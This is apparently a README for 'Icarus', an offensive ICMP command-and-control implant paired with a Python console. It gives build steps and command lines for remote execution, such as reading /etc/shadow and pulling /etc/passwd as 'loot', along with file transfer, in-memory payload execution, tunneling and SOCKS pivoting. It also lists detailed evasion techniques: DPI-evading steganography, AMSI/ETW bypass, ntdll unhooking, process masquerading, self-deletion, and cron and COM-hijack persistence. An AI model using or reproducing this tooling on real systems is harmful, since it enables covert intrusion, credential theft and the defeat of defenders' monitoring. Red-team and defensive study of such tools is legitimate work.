# Icarus

ICMP-based C2 implant. All traffic hides inside standard ping packets — no TCP, no UDP, no DNS. Designed to bypass NGFW deep packet inspection (Palo Alto, Fortinet, Check Point).

**For authorized penetration testing only.**

---

## Architecture

```
implant/
  icarus.c       Single-file C implant (2400+ lines)
  build.py       Polymorphic build system
  Makefile       Quick build

console/
  daedalus.py    Python C2 console (1000+ lines)
```

**Icarus** (implant) listens for ICMP Echo Requests, decrypts commands, executes them, and returns output in ICMP Echo Replies. 1:1 request/reply ratio — indistinguishable from normal pings.

**Daedalus** (console) sends encrypted commands and reassembles chunked output. Interactive shell, file transfer, TCP tunneling, SOCKS5 proxy.

---

## Build

### Polymorphic build (recommended)

Each binary is unique: randomized XOR key, re-encoded string tables, junk section, unique hash.

```bash
cd implant
python3 build.py                                # Linux x86_64
python3 build.py --arch aarch64                  # Linux ARM64
python3 build.py --arch arm                      # Linux ARM
python3 build.py --target windows                # Windows x64 (mingw)
python3 build.py --target windows --arch i686    # Windows x86
python3 build.py --all                           # All available targets
python3 build.py --debug                         # Debug build (no strip)
```

Supported architectures: `x86_64`, `i686`, `arm`, `aarch64`, `mips`, `mipsel`.

### Quick build

```bash
cd implant
make            # Linux native, stripped
make debug      # With symbols
```

Requires: `gcc`, `libssl-dev`.

### Console

```bash
pip install cryptography
```

---

## Usage

### Deploy

```bash
# Pipe key — no trace in history/ps/auditd
echo -n "mykey" | sudo ./icarus

# Interactive — prompts, no echo
sudo ./icarus

# Debug mode
sudo ./icarus -d -k mykey
```

The key is never hardcoded. The implant daemonizes, renames its process, self-deletes the binary from disk, and persists.

### Commands

```bash
# Remote execution
sudo python3 daedalus.py <target> -k <key> exec "id"
sudo python3 daedalus.py <target> -k <key> exec "cat /etc/shadow"

# File transfer
sudo python3 daedalus.py <target> -k <key> upload local.bin /tmp/remote.bin
sudo python3 daedalus.py <target> -k <key> download /etc/passwd ./loot.txt

# In-memory execution (no file on disk)
sudo python3 daedalus.py <target> -k <key> memexec ./payload.elf

# TCP tunnel through ICMP
sudo python3 daedalus.py <target> -k <key> tunnel 10.0.0.5:22 8022
# Then: ssh user@127.0.0.1 -p 8022

# SOCKS5 proxy through ICMP
sudo python3 daedalus.py <target> -k <key> socks 1080
# Then: proxychains nmap 10.0.0.0/24

# Multi-hop relay
sudo python3 daedalus.py <target> -k <key> relay 10.0.0.5

# Sleep / wake / kill
sudo python3 daedalus.py <target> -k <key> sleep
sudo python3 daedalus.py <target> -k <key> wake
sudo python3 daedalus.py <target> -k <key> selfdestruct
```

### Ghost mode (steganography)

Data hidden in naturally variable ICMP fields (timestamp LSBs). No encrypted payload visible — DPI sees normal pings.

```bash
sudo python3 daedalus.py <target> -k <key> -m ghost exec "whoami"
```

4 bytes/packet via LSB-2 encoding with keystream whitening. Slower, but invisible to deep packet inspection.

---

## Protocol

56-byte ICMP payloads (standard Linux ping size). Each packet: `[verb 1B][length 1B][data 10B]` encrypted with AES-256-GCM, padded with random bytes.

| Verb | Direction | Description |
|------|-----------|-------------|
| `E` | C2 → implant | Command chunk (10B segments) |
| `R` | C2 → implant | Execute assembled command |
| `P` | C2 → implant | Poll for output |
| `D` | C2 → implant | Download file from target |
| `U` | C2 → implant | Upload file chunk |
| `X` | C2 → implant | Upload end |
| `M` | C2 → implant | In-memory execute |
| `T` | C2 → implant | Open TCP tunnel |
| `F` | C2 → implant | Forward tunnel data |
| `C` | C2 → implant | Close tunnel channel |
| `Y` | C2 → implant | Set relay hop |
| `Z` | C2 → implant | Remove relay hop |
| `S`/`W` | C2 → implant | Sleep / Wake |
| `H` | C2 → implant | Hello (handshake) |
| `A` | C2 → implant | Activate ECDH session |
| `K` | C2 → implant | Self-destruct |

Reply codes: `0x81` (data), `0x82` (EOF), `0x83` (idle).

---

## Crypto

| Layer | Detail |
|-------|--------|
| Key derivation | PBKDF2-SHA256, 600k iterations |
| Symmetric | AES-256-GCM, per-packet random salt + IV |
| Key exchange | X25519 ECDH ephemeral |
| Session keys | SHA-256 ratchet, rotation every 256 packets |
| Memory | Keys wiped after each operation, DPAPI sleep encryption (Windows) |

---

## Evasion

### Network (DPI)

- 56-byte standard ping payloads, 1:1 request/reply ratio
- ICMP steganography (ghost mode): data in LSB-2 of variable fields
- Decoy pings to 8.8.8.8, 1.1.1.1, 9.9.9.9
- All strings XOR-encoded — nothing in cleartext
- Kernel ICMP reply suppression, manual reply to all pings

### Linux endpoint

- Double-fork daemonization + setsid
- Process masquerade: `kworker/0:1`, `migration/0`, `ksoftirqd/0`
- Self-delete via `/proc/self/exe` + unlink
- Persistence: hidden path + cron @reboot
- Decoy functions behind opaque predicates (fake PAM hijack, eBPF loader, etc.)
- Anti-analysis: TracerPid, ptrace self-attach, LD_PRELOAD detection, timing checks
- Sandbox scoring: CPU/RAM/disk heuristics, analysis tool detection (hashed names)

### Windows endpoint

- Dynamic API resolution via PE export table walk (djb2 hashing, clean IAT)
- ntdll unhooking via SEC_IMAGE remap + indirect syscalls
- Indirect syscalls: SSN extraction + `syscall;ret` gadget in ntdll (bypasses CIG)
- Hardware breakpoint AMSI/ETW bypass (patchless, VEH on DR0/DR1)
- Memory-patch fallback via indirect syscall NtProtectVirtualMemory
- DPAPI sleep encryption (CryptProtectMemory/CryptUnprotectMemory)
- Thread pool execution (natural `TppWorkerThread` call stack)
- COM CLSID hijack persistence (no Sysmon Event 1, no command-line logging)
- Drop path: `%LOCALAPPDATA%\Microsoft\OneDrive\OneDriveSync.exe`
- Enhanced sandbox detection: VM drivers, timing, registry, user activity
- NtQueryInformationProcess debug detection

### Polymorphic builds

- Random XOR key per build
- Re-encoded string tables
- Junk section with random data
- Unique hash — no two binaries match

---

## Platforms

| Platform | Status |
|----------|--------|
| Linux x86_64 | Full |
| Linux ARM/AARCH64 | Cross-compile ready |
| Linux MIPS/MIPSEL | Cross-compile ready |
| Linux i686 | Cross-compile ready |
| Windows x64 | Full (EDR evasion, persistence, DPAPI) |
| Windows x86 | Cross-compile ready |
| macOS | Basic (listener, crypto) |

---

## Disclaimer

This tool is for authorized security testing and research only. Unauthorized use on systems you do not own or have explicit permission to test is illegal.

License: MIT
